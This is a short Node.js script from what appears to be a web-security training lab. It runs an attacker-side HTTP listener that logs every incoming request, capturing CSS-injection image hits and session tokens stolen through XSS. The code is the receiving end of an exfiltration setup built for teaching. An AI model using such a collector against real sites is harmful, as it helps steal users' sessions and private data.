// Attacker-side listener for the CSS injection lab (Phase 2) and the XSS
// session-theft lab (Phase 3). Every request is logged, so one file shows
// both the CSS background-image hits and the stolen tokens.
//
// Usage:  node listener.js            (listens on 0.0.0.0:9000)
//         PORT=9100 LOG_FILE=x.log node listener.js

const http = require('http');
const fs = require('fs');
const path = require('path');

const PORT = Number(process.env.PORT || 9000);
const LOG_FILE = process.env.LOG_FILE || path.join(__dirname, 'leaks.log');

http
  .createServer((req, res) => {
    const line = `${new Date().toISOString()} ${req.method} ${req.url}`;
    console.log(line);
    fs.appendFileSync(LOG_FILE, line + '\n');

    // Reply 200 with no body: the browser treats it as a loaded background image.
    res.writeHead(200, { 'Content-Type': 'text/plain', 'Access-Control-Allow-Origin': '*' });
    res.end();
  })
  .listen(PORT, '0.0.0.0', () => {
    console.log(`Listening on :${PORT}, logging to ${LOG_FILE}`);
  });
